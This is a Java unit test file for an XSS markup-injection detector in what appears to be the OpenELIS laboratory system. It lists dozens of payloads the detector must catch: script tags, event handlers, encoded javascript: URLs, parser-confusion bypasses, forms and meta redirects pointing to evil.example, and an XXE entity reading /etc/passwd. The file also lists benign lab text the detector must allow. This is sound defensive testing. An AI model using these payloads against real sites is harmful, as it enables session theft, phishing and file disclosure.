package org.openelisglobal.security;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import java.nio.charset.StandardCharsets;
import java.util.List;
import org.junit.Test;

public class MarkupInjectionDetectorTest {

    private static final List<String> ATTACKS = List.of( //
            "<script>alert(1)</script>", //
            "<SCRIPT SRC=//evil.example/x.js></SCRIPT>", //
            "Result normal</script><script>alert(1)</script>", //
            "<script\n>alert(1)</script>", //
            "<script/src=//evil.example/x.js>", //
            "<img src=x onerror=alert(1)>", //
            "<IMG SRC=x ONERROR=\"alert(1)\">", //
            "<img/src=\"x\"/onerror=alert(1)>", //
            "<img src=x onerror\n=alert(1)>", //
            "<img src=x onerror=alert(1)//", //
            "<svg onload=alert(1)>", //
            "<svg><animate onbegin=alert(1) attributeName=x></svg>", //
            "<body onload=alert(1)>", //
            "<div style=\"color:red\" onmouseover=alert(1)>hover</div>", //
            "<details open ontoggle=alert(1)>", //
            "<x-custom onclick=alert(1)>click</x-custom>", //
            "<input autofocus onfocus=alert(1)>", //
            "<iframe src=//evil.example></iframe>", //
            "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\"></iframe>", //
            "<object data=//evil.example/x.swf></object>", //
            "<embed src=//evil.example/x.swf>", //
            "<applet code=x>", //
            "<math><maction actiontype=statusline>x</maction></math>", //
            "<style>@import 'https://evil.example/x.css';</style>", //
            "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">", //
            "<a href=\"javascript:alert(1)\">results</a>", //
            "<a href=\"JaVaScRiPt:alert(1)\">results</a>", //
            "<a href=\"java\tscript:alert(1)\">results</a>", //
            "<a href=\" javascript:alert(1)\">results</a>", //
            "<a href=\"&#106;avascript:alert(1)\">results</a>", //
            "<a href=\"&#x6A;avascript:alert(1)\">results</a>", //
            "<a href=\"&#0000106&#0000097vascript:alert(1)\">results</a>", //
            "<a href=\"javascript&colon;alert(1)\">results</a>", //
            "<a href=\"&Tab;javascript:alert(1)\">results</a>", //
            "<a href='vbscript:msgbox(1)'>results</a>", //
            "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">results</a>", //
            "<a href=\"data:   text/html,x\">results</a>", //
            "<button formaction=javascript:alert(1)>go</button>", //
            "<form action=\"https://evil.example/collect\"><button>Login</button></form>", //
            "<base href=\"https://evil.example/\">", //
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">", //
            "<link rel=stylesheet href=//evil.example/x.css>", //
            "javascript:alert(1)", //
            "  JavaScript:alert(document.cookie)", //
            "java\nscript:alert(1)", //
            "&#106;avascript:alert(1)", //
            "vbscript:msgbox(1)", //
            "&lt;script&gt;alert(1)&lt;/script&gt;", //
            "&#60;script&#62;alert(1)&#60;/script&#62;", //
            "&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;", //
            "<img alt=\">\" src=x onerror=alert(1)>", //
            "<img alt='>' src=x onerror=alert(1)>", //
            "<img alt=\"<\" src=x onerror=alert(1)>", //
            "<r><!--><img src=x alt=\"--><x a='\" onerror=alert(1) '/></r>", //
            "<r><!---><img src=x onerror=alert(1)>--></r>", //
            "<r><!-- x --!><img src=x onerror=alert(1)></r>", //
            "<r><![CDATA[><img src=x onerror=alert(1)>]]></r>", //
            "<x><?x ><img src=x onerror=alert(1)>?></x>", //
            "<xmp><a title=\"</xmp><img src=x onerror=alert(1)>\">", //
            "<!DOCTYPE samples><samples><sample sampleID='1' collector='x'/></samples>", //
            "<samples><sample collector='&#60;img src=x &#111;nerror=alert(1)&#62;'/></samples>", //
            "<a title=\"&lt;img src=x onerror=alert(1)&gt;\">x</a>");

    private static final List<String> LABORATORY_TEXT = List.of( //
            "onset=2 days, fever and chills", //
            "online=yes; result phoned to ward", //
            "Note: see section on=3", //
            "expression (gene) upregulated", //
            "expression(BRCA1) not detected", //
            "<5", //
            "< 10 copies/mL", //
            ">1:64", //
            "Result <LOD; repeat on a fresh sample", //
            "Result <LOQ online review pending", //
            "HIV-1 RNA <LOD; symptom onset=2 days", //
            "Viral load <LLOQ, onset = 3 days", //
            "Result <LOQ, online=yes, ongoing=no, onsite=ward 3", //
            "HbA1c < 7.0 % and glucose > 11 mmol/L", //
            "a<b and c>d", //
            "<base pair coverage 30x>", //
            "< script handling note", //
            "Patient's <reason onset> unknown", //
            "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==", //
            "https://openelis-global.org/docs?page=1&lang=fr", //
            "mailto:lab@example.org", //
            "Ékoué N'Guessan, réanalyse prévue à 14h", //
            "Use JavaScript to export the worklist", //
            "javascript is not needed here", //
            "<b>bold</b> and <i>italic</i>", //
            "&lt;b&gt;bold&lt;/b&gt; and Ref &lt;150", //
            "<a href=\"https://example.org/results\">results</a>", //
            "<a title=\"x<5\">ok</a>", //
            "<div xmlns=\"http://www.w3.org/1999/xhtml\"><p>Generated narrative</p></div>", //
            "x = 5 & y = 6", //
            "Na &amp; K, A &amp;&amp; B", //
            "Na+ 140, K+ 4.1, Cl- 101", //
            "HIV-1 RNA <50 copies/mL", //
            "p<0.05 versus baseline", //
            "Growth <10^3 CFU/mL", //
            "Target not detected (Ct <40)", //
            "eGFR <=60 mL/min", //
            "<-- see previous result", //
            "Ref: <1:20; result >1:640", //
            "<!-- prior <5, onset=2 days -->", //
            "");

    @Test
    public void attacks_areFound() {
        for (String attack : ATTACKS) {
            assertNotNull("not found: " + attack, MarkupInjectionDetector.findViolationInValue(attack));
        }
    }

    @Test
    public void laboratoryText_passes() {
        for (String text : LABORATORY_TEXT) {
            assertNull("refused: " + text, MarkupInjectionDetector.findViolationInValue(text));
        }
        assertNull(MarkupInjectionDetector.findViolation(null));
    }

    @Test
    public void findViolation_namesTheRule() {
        assertEquals("active-element", MarkupInjectionDetector.findViolation("<script>alert(1)</script>"));
        assertEquals("attribute-element", MarkupInjectionDetector.findViolation("<base href=\"//evil.example/\">"));
        assertEquals("event-handler", MarkupInjectionDetector.findViolation("<img src=x onerror=alert(1)>"));
        assertEquals("script-url", MarkupInjectionDetector.findViolation("<a href=\"javascript:alert(1)\">x</a>"));
        assertEquals("script-url", MarkupInjectionDetector.findViolation("javascript:alert(1)"));
        assertEquals("doctype", MarkupInjectionDetector.findViolation("<!doctype html><p>x</p>"));
        assertEquals("nested-markup", MarkupInjectionDetector.findViolation("&amp;amp;amp;amp;amp;lt;b&gt;"));
    }

    @Test
    public void secondReviewBypasses_areFound() {
        String[] attacks = { "[/*<img src=x onerror=alert(1)>*/]", "[\"<img src=x alt=\\u0022 onerror=alert(1)//>\"]",
                "[<img src=x alt=\\\" onerror=alert(1)//>]",
                "<xmp><a title=\"</xmp><img src=x title='\">' onerror=alert(1)>",
                "<textarea><a title=\"</textarea><img src=x title='\">' onerror=alert(1)>",
                "<title><a title=\"</title><img src=x title='\">' onerror=alert(1)>",
                "<noembed><a title=\"</noembed><img src=x title='\">' onerror=alert(1)>",
                "<noframes><a title=\"</noframes><img src=x title='\">' onerror=alert(1)>",
                "<samples><sample collector='&lt;xmp&gt;&lt;a title=\"&lt;/xmp&gt;&lt;img src=x title=&apos;\"&gt;&apos; onerror=alert(1)&gt;'/></samples>",
                "\" autofocus onfocus=alert(1) x=\"", "' onmouseover='alert(1)",
                "x\" style=x onpointerenter=alert(1) \"", "\" href=\"javascript:alert(1)",
                "<plaintext><img src=x onerror=alert(1)>" };
        for (String attack : attacks) {
            assertNotNull("not found: " + attack, MarkupInjectionDetector.findViolationInValue(attack));
        }
        String[] laboratoryText = { "In-frame deletion <frame 2> exon 19", "Insert <base length=500bp>",
                "<link id=12> between samples", "Data: text/html export attached",
                "Microfilariae <LOD onchocerca=negative", "Hb <A2 onfile=yes",
                "Patient said \"onset 2 days ago\", fever", "Ref \"normal\" <5 onload test pending",
                "Result 'positive' onset=2 days" };
        for (String text : laboratoryText) {
            assertNull("refused: " + text, MarkupInjectionDetector.findViolationInValue(text));
        }
    }

    @Test
    public void binaryText_skipsOnlyTheDecodingLimit() {
        String binary = "\u0089PNG\r\n\u001a\n\u0000&amp;amp;amp;amp;amp;amp;lt;b&gt;";
        assertNull(MarkupInjectionDetector.findViolationInBinary(binary));
        assertNotNull(MarkupInjectionDetector.findViolationInValue(binary));
        assertNotNull(MarkupInjectionDetector.findViolationInBinary("\u0000,<img src=x onerror=alert(1)>,"));
        assertNotNull(MarkupInjectionDetector.findViolationInBinary("\u0000<script>alert(1)</script>"));
        assertEquals("doctype", MarkupInjectionDetector.findViolationInBinary(
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY a \"&#38;#60;img src=x on\">]><r>&a;</r>\u0000"));
    }

    @Test
    public void thirdReviewBypasses_areFound() {
        String[] attacks = { "<!-- \" autofocus onfocus=alert(1) x=\"-->",
                "<b title='\" autofocus onfocus=alert(1) x=\"'>", "\" <!-- autofocus onfocus=alert(1) x=\"",
                "\" <? autofocus onfocus=alert(1) x=\"", "\" </ autofocus onfocus=alert(1) x=\"",
                "<!-- ' autofocus onfocus=alert(1) x='-->", "' <!-- autofocus onfocus=alert(1) x='",
                "\" onafterscriptexecute=alert(1) x=\"",
                "{\"description\":\"\\u003cimg\\u0020src=x\\u0020onerror=alert(1)\\u003e\"}x",
                "[\"\\u003csvg onload=alert(1)\\u003e\"] trailing",
                "<data><![CDATA[<]]>img src=x onerror=alert(1)></data>",
                "--!><a href=\"</textarea><a href=\"&#106;avascript:&#34; http-equiv=refresh<x",
                "&#38;#60;<image src=\"&Tab;>&lt;script:&#38;#60;<svg/>",
                "\t</java<x<a href='><a href='&#106;avascript:" };
        for (String attack : attacks) {
            assertNotNull("not found: " + attack, MarkupInjectionDetector.findViolationInValue(attack));
        }
        StringBuilder bundle = new StringBuilder("<Bundle xmlns=\"http://hl7.org/fhir\">");
        for (int i = 0; i < 8; i++) {
            bundle.append("<entry><resource><Questionnaire><title value=\"Intake ").append(i)
                    .append(", onset &lt;5 days\"/><status value=\"active\"/></Questionnaire></resource></entry>");
        }
        bundle.append("</Bundle>");
        assertNull(MarkupInjectionDetector.findViolationInValue(bundle.toString()));
        assertNull(MarkupInjectionDetector.findViolationInValue("<title>Lipid panel</title><p>Ref &lt;5</p>"));
    }

    @Test
    public void manyUnclosedComments_areReadInLinearTime() {
        long start = System.nanoTime();
        MarkupInjectionDetector.findViolationInValue("<!---->".repeat(150_000));
        MarkupInjectionDetector.findViolationInValue("<!--x--!>".repeat(110_000));
        MarkupInjectionDetector.findViolationInValue("<!-- -- -".repeat(110_000));
        long millis = (System.nanoTime() - start) / 1_000_000;
        assertTrue("comments took " + millis + " ms", millis < 5_000);
    }

    @Test
    public void attributesWithoutAValue_orOnWordsThatNameNoEvent_pass() {
        assertNull(MarkupInjectionDetector.findViolation("<img src=x onerror>"));
        assertNull(MarkupInjectionDetector.findViolation("<LOD onset=2 online=yes only=1 once=daily>"));
        assertNull(MarkupInjectionDetector.findViolation("<img/src=x/onerror=alert(1)>"));
        assertNotNull(MarkupInjectionDetector.findViolation("<LOD onsetx=2>"));
    }

    @Test
    public void decodeCharacterReferences_decodesAsABrowserDoes() {
        assertEquals("javascript:", MarkupInjectionDetector.decodeCharacterReferences("&#106;avascript&colon;"));
        assertEquals("javascript:", MarkupInjectionDetector.decodeCharacterReferences("&#x6a;avascript:"));
        assertEquals("<b>", MarkupInjectionDetector.decodeCharacterReferences("&#60;b&#62;"));
        assertEquals("<b>", MarkupInjectionDetector.decodeCharacterReferences("&lt;b&gt;"));
        assertEquals("<x", MarkupInjectionDetector.decodeCharacterReferences("&ltx"));
        assertEquals("�", MarkupInjectionDetector.decodeCharacterReferences("&#99999999;"));
        assertEquals("a & b &unknown; &#;", MarkupInjectionDetector.decodeCharacterReferences("a & b &unknown; &#;"));
        assertEquals("\t\n", MarkupInjectionDetector.decodeCharacterReferences("&Tab;&NewLine;"));
    }

    @Test
    public void isScriptUrl_trimsAndDropsAsTheUrlParserDoes() {
        assertTrue(MarkupInjectionDetector.isScriptUrl("\u0001 java\tscr\nipt:x"));
        assertTrue(MarkupInjectionDetector.isScriptUrl("DATA:\ttext/html,x"));
        assertFalse(MarkupInjectionDetector.isScriptUrl("data:image/png;base64,iVBORw0KGgo="));
        assertFalse(MarkupInjectionDetector.isScriptUrl("javascript is fine"));
        assertFalse(MarkupInjectionDetector.isScriptUrl("https://example.org/javascript:x"));
    }

    private static final String SAMPLE_XML = "<?xml version=\"1.0\" encoding=\"utf-8\"?><samples requiredBy=''>"
            + "<sample sampleID='4' date='30/11/2026' time='09:15' collector='Dr N&apos;Guessan onsite=yes' tests='401'"
            + " testSectionMap='' testSampleTypeMap='' panels='' rejected='false' rejectReasonId=''"
            + " initialConditionIds='' storageNotes='onshelf=3, prior &lt;5, &lt;LOD onset=2'"
            + " collectionConditions='on ice=yes' collectionMethod='venous &amp; capillary'"
            + " locationDetails='Ward 3 (onc)'/></samples>";

    @Test
    public void sampleXml_withUserTextInItsAttributes_passes() {
        assertNull(MarkupInjectionDetector.findViolationInValue(SAMPLE_XML));
    }

    @Test
    public void xmlValues_withMarkupInsideThem_areFound() {
        String[] attacks = { "<samples><sample collector=\"&lt;script&gt;alert(1)&lt;/script&gt;\"/></samples>",
                "<samples><sample onload=\"alert(1)\"/></samples>",
                "<div xmlns=\"http://www.w3.org/1999/xhtml\"><script>alert(1)</script></div>",
                "<div xmlns=\"http://www.w3.org/1999/xhtml\"><a href=\"&#106;avascript:alert(1)\">x</a></div>",
                "<div><img src=\"x\" onerror=\"alert(1)\"/></div>", "<a><![CDATA[<script>alert(1)</script>]]></a>",
                "<note>javascript:alert(1)</note>", "<svg xmlns=\"http://www.w3.org/2000/svg\"/>",
                "<x><!--><img src=x onerror=alert(1)>--></x>",
                "<?xml version=\"1.0\"?><!--><img src=x onerror=alert(1)>--><x/>",
                "<x></x><!-- trailing --><!--><svg onload=alert(1)>-->", "<a href=\"java\tscript:alert(1)\">x</a>",
                "<a href=\"java\nscript:alert(1)\">x</a>", "<a href=\"java&#9;script:alert(1)\">x</a>",
                "<x><form action=\"https://evil.example/collect\"/></x>",
                "<x><base href=\"https://evil.example/\"/></x>" };
        for (String attack : attacks) {
            assertNotNull("not found: " + attack, MarkupInjectionDetector.findViolationInValue(attack));
        }
    }

    @Test
    public void doctype_isRefused_soNoEntityCanHideMarkup() {
        assertEquals("doctype", MarkupInjectionDetector.findViolationInValue(
                "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>"));
        assertEquals("doctype", MarkupInjectionDetector.findViolationInValue("<!DOCTYPE samples><samples/>"));
    }

    @Test
    public void narrativesAndFhirXml_withOrdinaryContent_pass() {
        assertNull(MarkupInjectionDetector.findViolationInValue(
                "<div xmlns=\"http://www.w3.org/1999/xhtml\"><p>Haemoglobin <b>121</b> g/L, ref &lt;150</p>"
                        + "<a href=\"https://openelis-global.org\">info</a></div>"));
        String bundle = "<Bundle xmlns=\"http://hl7.org/fhir\"><meta><lastUpdated value=\"2026-11-30\"/></meta>"
                + "<link><relation value=\"self\"/><url value=\"https://example.org/fhir/Patient\"/></link>"
                + "<entry><resource><Medication><form><text value=\"tablet, onset=2 days\"/></form>"
                + "</Medication></resource></entry></Bundle>";
        assertNull(MarkupInjectionDetector.findViolationInValue(bundle));
    }

    @Test
    public void jsonInsideAValue_isDecodedBeforeItIsRead() {
        String[] attacks = { "{\"1\":\"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e\"}",
                "[\"ok\",\"\\u003cimg src=x onerror=alert(1)\\u003e\"]",
                "{\"wad\":\"{\\\"x\\\":\\\"\\\\u003csvg onload=alert(1)\\\\u003e\\\"}\"}",
                "{'note':'\\u003cscript\\u003e'}", "{note: \"\\u003cscript\\u003e\"}",
                "\"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e\"", "{\"\\u003cscript\\u003e\":1}",
                "[\"ok\", <script>alert(1)</script>]" };
        for (String attack : attacks) {
            assertNotNull("not found: " + attack, MarkupInjectionDetector.findViolationInValue(attack));
        }
        String[] laboratoryText = { "[{\"id\":\"12\",\"note\":\"onset=2 days <5\"}]", "[see note] onset=2 days",
                "\"quoted note\"", "{\"password\":\"\\u003cscript\\u003e\"}", "{\"values\":[\"<5\",\">1:64\"]}", "[]",
                "{a<b}" };
        for (String text : laboratoryText) {
            assertNull("refused: " + text, MarkupInjectionDetector.findViolationInValue(text));
        }
        assertNotNull("a field holding this text stores it as written",
                MarkupInjectionDetector.findViolationInValue("{\"password\":\"<script>\"}"));
    }

    @Test
    public void jsonBodies_areReadLeniently_andAsTextWhenUnreadable() {
        String[] attacks = { "{'note':'<script>alert(1)</script>'}", "{note: \"<script>alert(1)</script>\"}",
                "{\"n\": NaN, \"note\": \"<script>alert(1)</script>\"}",
                "// comment\n{\"note\": \"<script>alert(1)</script>\"}", "{\"a\": 1,, \"note\": \"<svg onload=1>\"}",
                "{\"note\"=>\"<script>alert(1)</script>\"}",
                "{\"a\":\"1\";\"note\":\"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e\"}" };
        for (String attack : attacks) {
            assertNotNull("not found: " + attack,
                    MarkupInjectionDetector.findViolationInJson(attack.getBytes(StandardCharsets.UTF_8)));
        }
        assertNull(MarkupInjectionDetector
                .findViolationInJson("{\"note\": \"onset=2 days\" broken".getBytes(StandardCharsets.UTF_8)));
        assertNull(MarkupInjectionDetector
                .findViolationInJson("{\"path\": \"C:\\new\\x41 <5\"; broken".getBytes(StandardCharsets.UTF_8)));

        String nested = "{\"n\":\"\\u003cscript\\u003e\"}";
        for (int level = 0; level < 6; level++) {
            nested = "{\"n\":\"" + nested.replace("\\", "\\\\").replace("\"", "\\\"") + "\"}";
        }
        assertNotNull(MarkupInjectionDetector.findViolationInJson(nested.getBytes(StandardCharsets.UTF_8)));
        assertEquals(MarkupInjectionDetector.ARRAY_ITEM,
                MarkupInjectionDetector.findViolationInJson("[\"<script>\"]".getBytes(StandardCharsets.UTF_8)).field());
    }

    @Test
    public void yamlBodies_areReadAsSpringBindsThem() {
        assertTrue(MarkupInjectionDetector.readsYaml());
        String[] attacks = { "description: \"<img src=x onerror=alert(1)>\"",
                "description: \"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e\"",
                "items:\n  - ok\n  - \"\\x3csvg onload=alert(1)\\x3e\"" };
        for (String attack : attacks) {
            assertNotNull("not found: " + attack,
                    MarkupInjectionDetector.findViolationInYaml(attack.getBytes(StandardCharsets.UTF_8)));
        }
        assertNull(MarkupInjectionDetector.findViolationInYaml(
                "description: \"HIV-1 RNA <LOD; symptom onset=2 days\"\nresult: <5".getBytes(StandardCharsets.UTF_8)));
    }

    @Test
    public void deeplyNestedMarkup_isReadInLinearTime() {
        int depth = 100_000;
        assertNull(MarkupInjectionDetector
                .findViolationInValue("<x>".repeat(depth) + "prior &lt;5" + "</x>".repeat(depth)));
        assertNotNull(MarkupInjectionDetector
                .findViolationInValue("<x>".repeat(depth) + "<y onclick=\"alert(1)\"/>" + "</x>".repeat(depth)));
    }

    @Test
    public void adversarialMegabyteInputs_areCheckedQuickly() {
        int n = 1_000_000;
        String[] inputs = { "<a src=" + " ".repeat(n) + "x", "<a href=\"" + " ".repeat(n), "<a" + " o".repeat(n / 2),
                "<a ".repeat(n / 3), "<".repeat(n), "&#106".repeat(n / 5), "&#".repeat(n / 2), "<!--" + "-".repeat(n),
                "<!--".repeat(n / 4), "<?".repeat(n / 2), "<a b='".repeat(n / 6), "<a b=&quot;".repeat(n / 11),
                "&amp;".repeat(n / 5), "[".repeat(n / 2) + "]".repeat(n / 2),
                "onset=2 days <5 expression (gene) ".repeat(n / 34) };
        long start = System.nanoTime();
        for (String input : inputs) {
            MarkupInjectionDetector.findViolationInValue(input);
        }
        long millis = (System.nanoTime() - start) / 1_000_000;
        assertTrue("15 megabyte-sized inputs took " + millis + " ms", millis < 20_000);
    }
}
